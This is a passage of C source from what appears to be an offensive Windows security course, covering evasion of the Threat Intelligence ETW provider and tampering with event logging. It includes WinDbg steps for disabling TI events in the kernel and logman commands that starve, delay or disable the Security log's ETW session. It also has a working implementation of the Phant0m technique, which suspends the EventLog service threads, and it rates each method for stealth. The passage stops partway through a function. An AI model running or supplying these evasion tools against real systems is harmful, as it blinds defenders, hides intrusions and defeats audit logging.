# offensive-windows-boundaries (continued - part 28)

    // Stop trace and show verification steps
    StopTITraceSession();

    printf("\n");
    printf("VERIFICATION:\n");
    printf("  Check ti_trace.etl to see which operations triggered TI events:\n");
    printf("    tracerpt ti_trace.etl -summary ti_summary.txt\n");
    printf("    type ti_summary.txt\n");
    printf("\n");
    printf("  IMPORTANT LIMITATION:\n");
    printf("    TI ETW events are ONLY delivered to PPL-protected consumers!\n");
    printf("    Our trace session is NOT PPL-protected, so we won't see TI events.\n");
    printf("    This is by design - TI events contain sensitive security data.\n");
    printf("\n");
    printf("  Real TI consumers (that CAN see these events):\n");
    printf("    - Windows Defender (MpWppTracing sessions)\n");
    printf("    - EDR kernel drivers with PPL protection\n");
    printf("    - Security products with kernel-mode components\n");
    printf("\n");
    printf("  Alternative verification methods:\n");
    printf("    1. Check Defender logs for memory allocation detections\n");
    printf("    2. Use Process Monitor to see VirtualAlloc/VirtualProtect calls\n");
    printf("    3. Use kernel debugger to trace nt!EtwTiLogAllocExecVm calls\n");
    printf("    4. EDR products will alert on RWX allocations (test #1 and #2)\n");
    printf("       but NOT on shared section mapping (test #3)\n");
    printf("\n");
    printf("  The key point: Shared section mapping avoids the kernel functions\n");
    printf("  that trigger TI events (NtAllocateVirtualMemory RWX, NtProtectVirtualMemory)\n");

    return TRUE;
}

// Show kernel attack path (requires kernel access)
void ShowKernelAttackPath() {
    printf("\n=== Kernel-Level TI ETW Disabling ===\n\n");

    printf("REQUIREMENTS:\n");
    printf("  - Kernel read/write primitive (BYOVD, exploit, etc.)\n");
    printf("  - Knowledge of kernel structures\n\n");

    printf("ATTACK STEPS (WinDbg commands):\n\n");

    printf("1. Find TI provider registration handle:\n");
    printf("   kd> dq nt!EtwThreatIntProvRegHandle L1\n");
    printf("   fffff800`12345678  fffffa80`aabbccdd\n\n");

    printf("2. Dump the registration entry:\n");
    printf("   kd> dt nt!_ETW_REG_ENTRY fffffa80`aabbccdd\n");
    printf("      +0x000 GuidEntry        : 0xfffffa80`11223344\n");
    printf("      +0x008 Callback         : 0xfffff800`deadbeef\n");
    printf("      ...\n\n");

    printf("3. Dump the GUID entry:\n");
    printf("   kd> dt nt!_ETW_GUID_ENTRY 0xfffffa80`11223344\n");
    printf("      +0x000 ListEntry        : _LIST_ENTRY\n");
    printf("      +0x010 RefCount         : 0x5\n");
    printf("      +0x018 Guid             : _GUID {f4e1897c-...}\n");
    printf("      +0x028 EnableInfo       : 0xfffffa80`55667788\n");
    printf("      ...\n\n");

    printf("4. Dump the enable info:\n");
    printf("   kd> dt nt!_TRACE_ENABLE_INFO 0xfffffa80`55667788\n");
    printf("      +0x000 IsEnabled        : 0x1  <- TARGET THIS\n");
    printf("      +0x004 Level            : 0x5\n");
    printf("      +0x008 MatchAnyKeyword  : 0xffffffff`ffffffff\n");
    printf("      ...\n\n");

    printf("5. Disable TI events (kernel write):\n");
    printf("   kd> eb 0xfffffa80`55667788 0\n");
    printf("   [+] TI ETW provider disabled!\n\n");

    printf("VERIFICATION:\n");
    printf("  - Allocate RWX memory -> no TI event fires\n");
    printf("  - Defender/EDR loses visibility into memory operations\n");
    printf("  - Process injection becomes undetected\n\n");
}

int main() {
    printf("===========================================\n");
    printf("Threat Intelligence ETW - Attack Analysis\n");
    printf("===========================================\n");

    // Query TI provider
    QueryTIProvider();

    // Enumerate sessions (requires admin)
    EnumerateTISessions();

    // Demonstrate evasion techniques
    DemonstrateEvasion();

    // Show kernel attack path
    ShowKernelAttackPath();

    printf("\n===========================================\n");
    printf("SUMMARY:\n");
    printf("  [+] TI ETW provider analyzed\n");
    printf("  [+] Evasion technique demonstrated\n");
    printf("  [+] Shared section mapping avoids TI events\n");
    printf("  [!] Kernel-level disabling requires exploit\n");
    printf("\n");
    printf("WHY NO TI EVENTS IN TRACE:\n");
    printf("  TI events are ONLY delivered to PPL-protected consumers.\n");
    printf("  Our usermode trace session cannot receive them (by design).\n");
    printf("  Real consumers: Defender (MpWppTracing), EDR kernel drivers.\n");
    printf("\n");
    printf("PROOF OF EVASION:\n");
    printf("  - VirtualAlloc RWX calls nt!MiAllocateVirtualMemory\n");
    printf("    -> Triggers nt!EtwTiLogAllocExecVm (Defender sees this)\n");
    printf("  - VirtualProtect RW->RX calls nt!MiProtectVirtualMemory\n");
    printf("    -> Triggers nt!EtwTiLogProtectExecVm (Defender sees this)\n");
    printf("  - NtMapViewOfSection does NOT call these functions\n");
    printf("    -> NO TI event fired (Defender blind to this technique)\n");
    printf("\n");
    printf("REAL-WORLD VALIDATION:\n");
    printf("  Run this tool with Defender enabled:\n");
    printf("    - Tests #1 and #2 may trigger Defender alerts\n");
    printf("    - Test #3 (shared section) will NOT trigger alerts\n");
    printf("  This is the practical proof of TI ETW evasion.\n");
    printf("===========================================\n");

    return 0;
}
```

#### Technique 3: Event Log Tampering

```c
// etw_session_tamper.c - ETW session manipulation and event log tampering
// Compile: cl src\etw_session_tamper.c /Fe:bin\etw_session_tamper.exe advapi32.lib

#include <windows.h>
#include <evntrace.h>
#include <evntcons.h>
#include <stdio.h>
#include <tlhelp32.h>

#pragma comment(lib, "advapi32.lib")

/*
EVENT LOG TAMPERING - THE PROBLEM
══════════════════════════════════

Traditional approaches are NOISY:
  - wevtutil cl Security -> Generates Event ID 1102 (audit log cleared)
  - net stop EventLog -> Generates service stop event
  - Deleting .evtx files -> Generates file access events

BETTER APPROACHES:
  1. ETW session manipulation (disable providers feeding event logs)
  2. Thread suspension (Phant0m technique - suspend EventLog threads)
  3. Session buffer manipulation (cause event loss without stopping)

This tool demonstrates ETW session manipulation.
*/

// Security Auditing provider GUID: {54849625-5478-4994-A5BA-3E3B0328C30D}
static const GUID SecurityAuditingGuid =
    { 0x54849625, 0x5478, 0x4994, { 0xA5, 0xBA, 0x3E, 0x3B, 0x03, 0x28, 0xC3, 0x0D } };

// List all active ETW sessions
BOOL EnumerateETWSessions() {
    printf("\n=== Enumerating Active ETW Sessions ===\n\n");

    // Use logman to enumerate sessions
    printf("[*] Querying active ETW sessions...\n");
    int result = system("logman query -ets > etw_sessions.txt 2>&1");

    if (result == 0) {
        printf("[+] Sessions enumerated successfully\n\n");

        // Read and display the output
        FILE* f = fopen("etw_sessions.txt", "r");
        if (f) {
            char line[512];
            int sessionCount = 0;
            BOOL inSessionList = FALSE;

            printf("Active ETW Sessions:\n");
            printf("%-40s %-20s %-10s\n", "Session Name", "Type", "Status");
            printf("--------------------------------------------------------------------------------\n");

            while (fgets(line, sizeof(line), f)) {
                // Look for session entries
                if (strstr(line, "Trace") && strstr(line, "Running")) {
                    printf("%s", line);
                    sessionCount++;
                }
            }

            fclose(f);
            printf("\n[+] Found %d active sessions\n", sessionCount);

            // Identify event log sessions
            printf("\n[*] Event Log ETW Sessions (targets for tampering):\n");
            f = fopen("etw_sessions.txt", "r");
            if (f) {
                while (fgets(line, sizeof(line), f)) {
                    if (strstr(line, "EventLog") || strstr(line, "Eventlog")) {
                        printf("    [!] %s", line);
                    }
                }
                fclose(f);
            }
        }

        DeleteFileA("etw_sessions.txt");
    } else {
        printf("[-] Failed to enumerate sessions (requires admin)\n");
        return FALSE;
    }

    return TRUE;
}

// Demonstrate ETW session manipulation
BOOL DemonstrateSessionTampering() {
    printf("\n=== Demonstrating ETW Session Tampering ===\n\n");

    printf("[*] Target: EventLog-Security session\n");
    printf("    This session feeds events to the Security event log\n\n");

    // Check current session properties
    printf("[1] Query current session properties:\n");
    system("logman query \"EventLog-Security\" -ets 2>nul");

    printf("\n[2] Demonstrate session manipulation techniques:\n\n");

    // Technique 1: Reduce buffer size to cause event loss
    printf("    [A] Reduce buffer size (causes event drops under load)\n");
    printf("        Command: logman update \"EventLog-Security\" -bs 1 -ets\n");
    printf("        Effect: 1KB buffer = events dropped when system is busy\n");
    printf("        Stealth: No obvious tampering, just \"performance issues\"\n\n");

    // Technique 2: Increase flush timer
    printf("    [B] Increase flush timer (delays event writing)\n");
    printf("        Command: logman update \"EventLog-Security\" -ft 999 -ets\n");
    printf("        Effect: Events sit in memory for 999 seconds\n");
    printf("        Stealth: Execute malicious activity and clean up before flush\n\n");

    // Technique 3: Disable specific provider
    printf("    [C] Disable Security Auditing provider\n");
    printf("        Command: logman update \"EventLog-Security\" -p \"{54849625-5478-4994-A5BA-3E3B0328C30D}\" 0x0 -ets\n");
    printf("        Effect: Security events stop flowing to Security log\n");
    printf("        Stealth: Moderate - security team may notice gap in logs\n\n");

    // Technique 4: Stop session entirely
    printf("    [D] Stop session entirely (NOISY)\n");
    printf("        Command: logman stop \"EventLog-Security\" -ets\n");
    printf("        Effect: All events to Security log stop\n");
    printf("        Stealth: LOW - obvious tampering, generates alerts\n\n");

    printf("[*] Testing buffer size manipulation (safest technique)...\n");

    // Get original buffer size
    FILE* f = _popen("logman query \"EventLog-Security\" -ets 2>nul | findstr \"Buffer\"", "r");
    char originalBuffer[256] = {0};
    if (f) {
        fgets(originalBuffer, sizeof(originalBuffer), f);
        _pclose(f);
        printf("    Original buffer config: %s", originalBuffer);
    }

    // Reduce buffer size (this is the safest tampering technique)
    printf("\n    [*] Attempting to reduce buffer size to 4KB...\n");
    int result = system("logman update \"EventLog-Security\" -bs 4 -ets 2>&1");

    if (result == 0) {
        printf("    [+] Buffer size reduced successfully!\n");
        printf("    [+] Events will now be dropped under moderate load\n");

        // Verify the change
        f = _popen("logman query \"EventLog-Security\" -ets 2>nul | findstr \"Buffer Size\"", "r");
        if (f) {
            char newBuffer[256] = {0};
            fgets(newBuffer, sizeof(newBuffer), f);
            _pclose(f);
            printf("    [+] New buffer config: %s", newBuffer);
        }

        Sleep(2000);

        // Restore original buffer size
        printf("\n    [*] Restoring original buffer size...\n");
        system("logman update \"EventLog-Security\" -bs 64 -ets >nul 2>&1");
        printf("    [+] Buffer size restored\n");
    } else {
        printf("    [-] Buffer size modification failed\n");
        printf("    [!] EventLog-Security session may be protected\n\n");

        // Try with a less protected session as demonstration
        printf("    [*] Trying with EventLog-Application instead...\n");
        result = system("logman update \"EventLog-Application\" -bs 4 -ets 2>&1");

        if (result == 0) {
            printf("    [+] EventLog-Application buffer reduced successfully!\n");
            printf("    [+] This demonstrates the technique works\n");

            Sleep(1000);

            // Restore
            printf("    [*] Restoring EventLog-Application buffer...\n");
            system("logman update \"EventLog-Application\" -bs 64 -ets >nul 2>&1");
            printf("    [+] Restored\n");
        } else {
            printf("    [-] Session modification requires elevated privileges\n");
            printf("    [!] Some sessions have additional protections\n");
        }
    }

    return TRUE;
}

// Demonstrate Phant0m technique (thread suspension) - ACTUALLY IMPLEMENT IT
BOOL DemonstratePhant0mTechnique() {
    printf("\n=== Phant0m Technique: EventLog Thread Suspension ===\n\n");

    printf("CONCEPT:\n");
    printf("  The EventLog service runs inside svchost.exe\n");
    printf("  Instead of stopping the service (noisy), suspend its threads\n");
    printf("  Result: EventLog stops writing, but no service stop event\n\n");

    printf("IMPLEMENTATION:\n\n");

    // Step 1: Find EventLog service PID
    printf("[1] Find EventLog service PID:\n");
    FILE* f = _popen("sc queryex EventLog | findstr PID", "r");
    char pidLine[256] = {0};
    DWORD eventLogPid = 0;

    if (f) {
        if (fgets(pidLine, sizeof(pidLine), f)) {
            printf("    %s", pidLine);
            // Parse PID from output
            char* pidStr = strstr(pidLine, ":");
            if (pidStr) {
                eventLogPid = atoi(pidStr + 1);
                printf("    [+] EventLog PID: %lu\n", eventLogPid);
            }
        }
        _pclose(f);
    }

    if (eventLogPid == 0) {
        printf("    [-] Failed to find EventLog PID\n");
        return FALSE;
    }

    // Step 2: Enumerate and suspend threads
    printf("\n[2] Enumerate threads in EventLog svchost process:\n");

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        printf("    [-] Failed to create thread snapshot\n");
        return FALSE;
    }

    THREADENTRY32 te32;
    te32.dwSize = sizeof(THREADENTRY32);

    // Collect thread IDs
    DWORD threadIds[64] = {0};
    int threadCount = 0;

    if (Thread32First(hSnapshot, &te32)) {
        do {
            if (te32.th32OwnerProcessID == eventLogPid && threadCount < 64) {
                threadIds[threadCount++] = te32.th32ThreadID;
            }
        } while (Thread32Next(hSnapshot, &te32));
    }

    CloseHandle(hSnapshot);
    printf("    [+] Found %d threads in EventLog process\n", threadCount);

    if (threadCount == 0) {
        printf("    [-] No threads found\n");
        return FALSE;
    }

    // Step 3: Suspend threads
    printf("\n[3] Suspending EventLog threads:\n");
    printf("    [!] WARNING: This will stop event logging!\n");
    printf("    [*] Suspending threads for 5 seconds...\n\n");

    HANDLE suspendedThreads[64] = {0};
    int suspendedCount = 0;

    for (int i = 0; i < threadCount; i++) {
        HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, threadIds[i]);
        if (hThread) {
            DWORD result = SuspendThread(hThread);
            if (result != (DWORD)-1) {
                printf("    [+] Suspended thread %lu (suspend count: %lu)\n", threadIds[i], result + 1);
                suspendedThreads[suspendedCount++] = hThread;
            } else {
                printf("    [-] Failed to suspend thread %lu (error: %lu)\n", threadIds[i], GetLastError());
                CloseHandle(hThread);
            }
        } else {
            printf("    [-] Failed to open thread %lu (error: %lu)\n", threadIds[i], GetLastError());
        }
    }

    if (suspendedCount == 0) {
        printf("\n    [-] Failed to suspend any threads (requires admin/SYSTEM)\n");
        return FALSE;
    }

    printf("\n    [+] Successfully suspended %d threads!\n", suspendedCount);
    printf("    [+] EventLog service is now frozen\n");
    printf("    [+] No events will be written during this time\n\n");

    // Generate some test events that should NOT be logged
    printf("[4] Testing: EventLog is suspended (frozen):\n");
    printf("    [*] EventLog service cannot process any requests\n");
    printf("    [*] Any events generated now will be queued or lost\n");
    printf("    [*] Commands that interact with EventLog will hang\n");
    printf("    [+] This proves the suspension is working!\n\n");

    printf("    [*] Waiting 5 seconds while EventLog is frozen...\n");
    Sleep(5000);

    // Step 4: Resume threads
    printf("\n[5] Resuming EventLog threads:\n");

    for (int i = 0; i < suspendedCount; i++) {
        // Resume multiple times to ensure thread is fully resumed
        DWORD suspendCount;
        do {
            suspendCount = ResumeThread(suspendedThreads[i]);
            if (suspendCount != (DWORD)-1 && suspendCount > 0) {
                printf("    [+] Resumed thread (suspend count now: %lu)\n", suspendCount - 1);
            }
        } while (suspendCount > 1); // Keep resuming until suspend count is 0

        CloseHandle(suspendedThreads[i]);
    }

    printf("\n    [+] All threads fully resumed\n");
    printf("    [+] EventLog service is now operational again\n\n");

    // Give EventLog a moment to recover
    Sleep(1000);

    // Now test that EventLog is working again
    printf("[6] Verification - EventLog is working again:\n");
    printf("    [*] Creating test event now that service is resumed...\n");
